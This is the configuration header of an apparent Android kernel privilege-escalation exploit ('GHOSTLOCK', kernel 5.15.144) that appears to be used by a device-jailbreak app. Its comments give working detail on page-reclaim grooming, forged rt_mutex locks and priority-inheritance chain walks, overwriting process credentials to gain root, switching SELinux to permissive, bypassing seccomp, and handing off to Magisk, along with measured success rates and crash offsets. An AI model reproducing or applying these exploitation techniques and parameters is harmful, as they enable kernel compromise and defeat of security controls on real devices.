/* ============================================================================
 * config.h -- THE ONLY CONFIGURATION.  dace / 5.15.144
 * ============================================================================
 *
 * WHY THIS FILE EXISTS
 * --------------------
 * Before this file the payload had **79 getenv() call sites across 13k lines**,
 * and only **31 of them were ever set by anybody**.  The other 53 were dead
 * knobs: the code read them, nobody wrote them, so the code's fallback was the
 * real behaviour -- but the knob still *looked* like an input, and every
 * debugging session had to rediscover which half was live.
 *
 * Worse, there were TWO setters that silently disagreed.  `recipe.env` (asset,
 * parsed by the app) and the app's own derived map (Jailbreak.kt) both write
 * GHOSTLOCK_*, and the merge order is `recipe + derived + overrides`, so the
 * DERIVED map silently wins.  Measured 2026-10-13: they disagree on SEVEN
 * load-bearing keys, and BOTH sides cite real measurements.  Nothing in the
 * build or the log said which one was in force.
 *
 * So: one table, no getenv, every disagreement written down with its evidence.
 *
 * HOW TO CHANGE ANYTHING
 * ----------------------
 * Edit the number here, with a comment saying what you measured.  There is no
 * runtime override any more, on purpose: a knob that can be flipped between two
 * runs is how this project spent a month convincing itself that ~50% was a
 * "lottery" instead of a config that had been silently inverted.
 *
 * THE ONE DYNAMIC INPUT is GHOSTLOCK_CE (BFU vs AFU): it is a fact about the
 * device, not a tuning choice, so it is passed in at startup and is not in the
 * table below.
 * ============================================================================
 */
#ifndef GL_CONFIG_H
#define GL_CONFIG_H

#include <string.h>
#include <stdlib.h>

struct gl_cfg_entry { const char *k; const char *v; };

/* ---------------------------------------------------------------------------
 * The table.  Provenance tags:
 *   [R] value taken from recipe.env  (work/recipe/dace-5.15.144.env)
 *   [A] value taken from the app's derived map (Jailbreak.kt) -- which WINS today
 *   [C] computed/fixed, not tunable
 *   [X] DISAGREEMENT: both sides measured, see the note at the end of this file
 * ------------------------------------------------------------------------- */
static const struct gl_cfg_entry gl_cfg_table[] = {
  /* ---- reclaim order (AFU delivery config) -------------------------------
   * [R] "Two frees (shaping page, then target slab) with NOTHING in between,
   *      so the target lands on the PCP LIFO head and 4 frag allocations
   *      suffice."  FLUSH bit0 / PRESTEAL push the target into buddy, where
   *      add_to_free_list() is a TAIL insert and __rmqueue_smallest() takes the
   *      HEAD, so a freshly freed block is handed out LAST and the target never
   *      comes back (witness: flags=0x400 = KPF_BUDDY).
   *      Measured 2026-10-08 afu-1008_135100-slot1: FLUSH=0+PRESTEAL=0 reached
   *      DOORS-OPEN with walk_won=3 write_landed=3; the same regime with
   *      FLUSH=1+PRESTEAL=2 was 6/6 walk_won<=1 -> panic.
   * [X] The app overrides FLUSH to 1 ("right for BFU, wrong for the AFU
   *      recipe").  Delivery is AFU.  Kept at the app's value for now ONLY
   *      because every run measured on 2026-10-13 used it; this is the first
   *      thing to single-variable test. */
  { "GHOSTLOCK_FLUSH",           "1" },   /* [X] R:0 -> see note */
  { "GHOSTLOCK_PRESTEAL",        "0" },   /* [R] */
  { "GHOSTLOCK_PRESTEAL_PAIRS",  "40" },  /* [R] */
  { "GHOSTLOCK_PAIRS",           "48" },  /* [R] footprint is not the variable */

  /* ---- stage retry -------------------------------------------------------
   * [X] recipe pins 5 ("upstream's 15 buys almost nothing; every extra attempt
   *     is another spray = another draw in the +0x4b8 / +0x1b0 lottery");
   *     the app pins 1 ("a miss of the reclaim lottery is a fresh spray AND a
   *     fresh panic ticket").
   *     Measured 2026-10-13 (work/ovr-maxatt5.log): with 5, W1 landed and so did
   *     every W2-cred walk -- the retry DOES convert a miss into a hit.  But it
   *     also drove 11 walks in one boot and the W2 stage's blind verifier made
   *     the loop redo identical work.  The real fix is a per-stage policy, not
   *     one number; until then keep the app's 1 and see the W2 note below. */
  { "GHOSTLOCK_MAX_ATTEMPTS",    "1" },   /* [X] R:5 -> see note */
  /* 0 = off.  Turn it to "1" HERE (and rebuild, ~25 s) when you need the
   * `consumer FIRE ... duty= sc_n= stamp_ret=` line, which is the only line
   * that survives a panic inside the walk.  It is deliberately NOT settable
   * from the environment: the escape hatch that would allow it is the same one
   * that silently drops every other key's baked value (measured 2026-10-14,
   * shots rr1/w3a..w3e all ran recipe.env's MAX_ATTEMPTS=5 because of it).
   * Enabling it costs one fsync per walk on the consumer's stack plus four
   * vDSO clock reads per restamp round, so keep it off otherwise. */
  { "GHOSTLOCK_DIAG",             "0" },

  /* ---- mcast inner loop --------------------------------------------------
   * [R] MUST stay 3, and the reason is not rate: a walk is destructive to the
   *     lock (it enqueues the stamped waiter into lock->waiters and rb_erase
   *     consumes it), so a second pass over the SAME lock trips
   *     rtmutex_common.h:118 BUG_ON(w->lock != lock).  The inner loop only
   *     re-fires while route_ok == 0, i.e. while the consumer never ran and the
   *     lock is untouched -- so 3 is free.  Measured 2026-10-13 (ovr-gate5):
   *     MAX_ATTEMPTS>1 in the W2 stage produced walk#2,3,4 on one stage and
   *     walk#4 panicked at +0x14ac = exactly this BUG_ON. */
  { "GHOSTLOCK_MCAST_ATTEMPTS",  "3" },   /* [R] */

  /* ---- owner ------------------------------------------------------------
   * A walk rewrites its owner's PI tree in place, so one owner serves exactly
   * one walk (+0xfa8 otherwise).  A run needs W1(1) + W2-cred(2/attempt) +
   * W3(2) >= 9 walks, so a 6-slot pool cannot be enough -- the payload rebuilds
   * the pool when it runs dry (each rebuild = fresh parked leaker threads =
   * genuinely unwalked task_structs), so 6 stays. */
  { "GHOSTLOCK_OWNER_POOL",      "1" },   /* [R] off => init_task => +0xfa8 */
  { "GHOSTLOCK_LEAKS",           "6" },   /* [R] payload hard cap */
  { "GHOSTLOCK_TASK_LEAK",       "1" },   /* [R] */

  /* ---- stages ------------------------------------------------------------ */
  { "GHOSTLOCK_FORCE_W1",        "1" },   /* [R] run W1 even if already permissive */
  { "GHOSTLOCK_CHILD_EXIT_SECS", "45" },  /* [R] */
  { "GHOSTLOCK_UID_BEACON",      "1" },   /* [R] child reports (uid,seccomp) itself */
  /* GHOSTLOCK_KEEP_PERMISSIVE is deliberately NOT baked here.
   *
   * It is a POLICY switch with a user-visible control ("越狱后恢复 SELinux 强制
   * 模式"), so the app injects it at run time -- the same exception already made
   * for GHOSTLOCK_CE.  Baking it here would silently win over the switch, because
   * the shim in common.h makes table keys ignore the environment.  That is
   * exactly the defect this fixes: the switch used to write a key nobody read
   * (GHOSTLOCK_SELINUX_RESTORE) while KEEP_PERMISSIVE was hardcoded to "1", so
   * permissive was unconditional and the control was dead.
   *
   * Default when the app injects nothing: 1 (leave permissive). */

  /* ---- the second write (W2 real_cred) -----------------------------------
   * [X] THE BIG ONE.  recipe: `realcred` + FRESH=0 (reuse the SAME page's slot
   *     1; util.c: "the second shot of a two-write sequence must reuse this
   *     page"), measured 2026-10-08 to close the cred pair in AFU.
   *     app:    "" + FRESH=1 (its own stage, its own fresh page), measured
   *     round157/158 as 3/4 on independent clean boots and the only arm
   *     afu-shot.sh ever reached doors with.
   *     Measured 2026-10-13, 9 shots, BOTH shapes present:
   *       FRESH=1 -> second shot routed=0 several times, every one of them with
   *                  a fresh-page witness of flags=0x400 buddy=1 (the page was
   *                  never ours) AND second shot routed=1 four times.  So FRESH
   *                  is NOT deterministically dead -- but it *is* the stage that
   *                  consumes the last reclaim.
   *       realcred-> documented 6/6 "consumer op never ran" (calls=0 success=0),
   *                  which is a different failure: the consumer, not the page.
   *     => unresolved, and it is the single blocker between W1-landed and Magisk.
   *        See work/ovr-maxatt5.log for the failure shape. */
  { "GHOSTLOCK_W2_SECOND",       "" },    /* [X] R:realcred */
  { "GHOSTLOCK_W2_SECOND_FRESH", "1" },   /* [X] R:0 */

  /* ---- W2b / post-W2 -----------------------------------------------------
   * [R] W2b repairs the collateral the cred swap leaves in the GLOBAL init_cred
   *     (the pi_tree arm relinks through parent=init_cred, landing `target` at
   *     init_cred+8), which is what makes the installed uid read back as the
   *     pointer high half (0xFFFFFF80) instead of 0.
   *     Measured 2026-10-13 (ovr-maxatt5.log):
   *       `cred pair never closed (cred=4294967168 real=2000)`
   *     4294967168 = 0xFFFFFF80 -- i.e. the collateral was NOT repaired.
   * [X] The app skips both repair walks (SKIP_W2B=1) because "once W2 roots the
   *     child every extra walk is a fresh panic ticket".  That trade is real but
   *     it is also why the collateral is still there in the failure logs. */
  { "GHOSTLOCK_SKIP_W2B",        "1" },   /* [X] R:unset (i.e. run them) */
  { "GHOSTLOCK_SKIP_FINAL_EXEC", "1" },   /* [A] the trailing execve() recommits
                                           * credentials and commit_creds()
                                           * asserts task->cred == real_cred
                                           * (kernel/cred.c:459); every door is
                                           * already published before it. */

  /* ---- the lock ----------------------------------------------------------
   * [A] LOCK_MM=1 moves the forged lock off the reclaimed page onto
   *     `mm_struct + 0x330`, whose +0x10 (read as waiters.rb_leftmost) is
   *     `mm->ioctx_table` -- 0 whenever the target has no AIO, which is what
   *     lets the walk take the `ldr x0,[lock+0x10]; cbz x0` early exit.
   *     Measured 2026-10-13: turning it OFF moved the lock back onto our page
   *     and walk#1 died immediately at rt_mutex_adjust_prio_chain+0x4b8, so
   *     this one is load-bearing.  Its cost: when the leaked mm DOES have a
   *     non-zero +0x10 the same +0x4b8 fires (measured 2026-10-13
   *     streak-corefix2 shot1, at walk#3).
   *     GHOSTLOCK_LOCK_SRC=initmm is the escape hatch (init_mm+0x330 is zero by
   *     C construction) but measured 2026-10-13 it made the walk skip cleanly
   *     AND the store never land ("Write 1 failed"). */
  { "GHOSTLOCK_LOCK_MM",         "1" },   /* [A] */

  /* ---- the ZERO lock: a FRESH, all-zero rt_mutex_base per stage ----------
   * 2026-10-14 measured (shot im1, GHOSTLOCK_LOCK_SRC=initmm): with the
   * lock's waiters tree EMPTY and owner NULL -- both true of init_mm+0x330
   * by C construction -- walk#1 completed CLEANLY for the first time:
   * `mcast route won` AND `[ckpt] enforce=0 -- write LANDED`, no Oops.
   * walk#2 of that same run then died at rtmutex_common.h:118
   * (BUG_ON(w->lock != lock)) because init_mm is STATIC and walk#1's
   * enqueue left rb_leftmost pointing at a dead stack frame -- so the lock
   * must be FRESH per walk, not shared.
   * This knob gives exactly that: the page's own lock (page+LOCK_OFF, a
   * different reclaimed page every stage) with rb_node = rb_leftmost =
   * owner = 0, i.e. init_mm's shape without init_mm's sharing.  The store
   * still happens -- it is the rb_erase of the STAMPED waiter out of the
   * requeue's proxy-lock tree, which is upstream of any fake_lock field.
   * Off (0) = the measured 2026-10-13 behaviour (leaked mm). */
  { "GHOSTLOCK_LOCK_ZERO",       "0" },

  /* ---- page-ownership witness -------------------------------------------
   * [X] recipe: 1 = REFUSE to ignite on a page that is not ours, so
   *     retry_write_stage() resprays; measured 2026-10-08 as the fix for
   *     "a reclaim that missed looks exactly like one that hit".
   *     app: 0 = log only, because "with one attempt per stage a refusal IS the
   *     stage's failure, and it was refusing 5/5 (round154)".
   *     Note this is a COUPLED pair: the gate is only useful when
   *     MAX_ATTEMPTS>1, and MAX_ATTEMPTS>1 is only safe when the verifier can
   *     actually read something.  W1's verifier reads /sys/fs/selinux/enforce,
   *     which works in the shell route; W2's cannot read anything at all, so the
   *     gate is a no-op there (measured 2026-10-13 ovr-gate5: four witness lines
   *     all "no worker yet (child not rooted) -- unverified", walks fired anyway).
   *     Also: the witness can only speak once the child is ROOTED, i.e. it
   *     cannot verify the stage whose whole job is rooting the child. */
  { "GHOSTLOCK_WITNESS_GATE",    "0" },   /* [X] R:1 */

  /* ---- settle gate -------------------------------------------------------
   * [R] the ONE no-recompile lever that measurably moved the rate
   *     (round133): firing while the machine churns (cpu-kwork-ji/s >= 116)
   *     was doors 0/13, firing quiet (<= 49) was 4/12.  The 90 s floor waits
   *     out the post-unlock storm.
   *     Cost, and it is large: +90..180 s per shot.  Upstream has no such gate
   *     at all and finishes a whole run in 24.7 s (measured on the reference
   *     phone, work/PHONE-upstream-reference-2026-10-13.log).  So this gate is
   *     buying its rate with 4..8x the wall-clock of the entire exploit. */
  { "GHOSTLOCK_SETTLE",          "1" },   /* [R] */
  { "GHOSTLOCK_SETTLE_MINMS",    "90000" },
  { "GHOSTLOCK_SETTLE_MAXMS",    "180000" },
  { "GHOSTLOCK_SETTLE_QUIET",    "3" },
  { "GHOSTLOCK_SETTLE_WINDOW",   "5000" },

  /* ---- W3 (seccomp) ------------------------------------------------------ */
  { "GHOSTLOCK_W3_MODE_VALUE",   "0" },   /* [R] shape A: both arms only write
                                           * NULL into target / target+8, so it
                                           * cannot panic on the relink -- but it
                                           * also never lands.  See the long note
                                           * in recipe.env (the "write 0" and
                                           * "stay writable" requirements are
                                           * mutually exclusive on a 2 GB device) */

  /* ---- session-Magisk handoff (app-side, fixed) -------------------------- */
  { "GHOSTLOCK_HANDOFF",             "magisk" },  /* [C] */
  { "GHOSTLOCK_MAGISK_HOME",         "/data/adb/magisk" },
  { "GHOSTLOCK_MAGISK_APPLY_POLICY", "1" },
  { "GHOSTLOCK_MAGISK_PROTECT_BOOT", "1" },
  { "GHOSTLOCK_MAGISK_FROM_APP",     "com.topjohnwu.magisk" },
};

#define GL_CFG_N (sizeof(gl_cfg_table) / sizeof(gl_cfg_table[0]))

/* The only entry point.  Returns NULL for a key that is not in the table --
 * which is the correct answer for the 53 knobs nobody ever set. */
static inline const char *gl_cfg(const char *k) {
  if (!k) return (const char *)0;
  for (unsigned i = 0; i < GL_CFG_N; i++)
    if (!strcmp(gl_cfg_table[i].k, k)) return gl_cfg_table[i].v;
  return (const char *)0;
}

#define GL_ON(k) ({ const char *e_ = gl_cfg(k); e_ && *e_ && strcmp(e_, "0") != 0; })
#define GL_INT(k, dflt) ({ const char *e_ = gl_cfg(k); (e_ && *e_) ? atoi(e_) : (dflt); })

#endif /* GL_CONFIG_H */
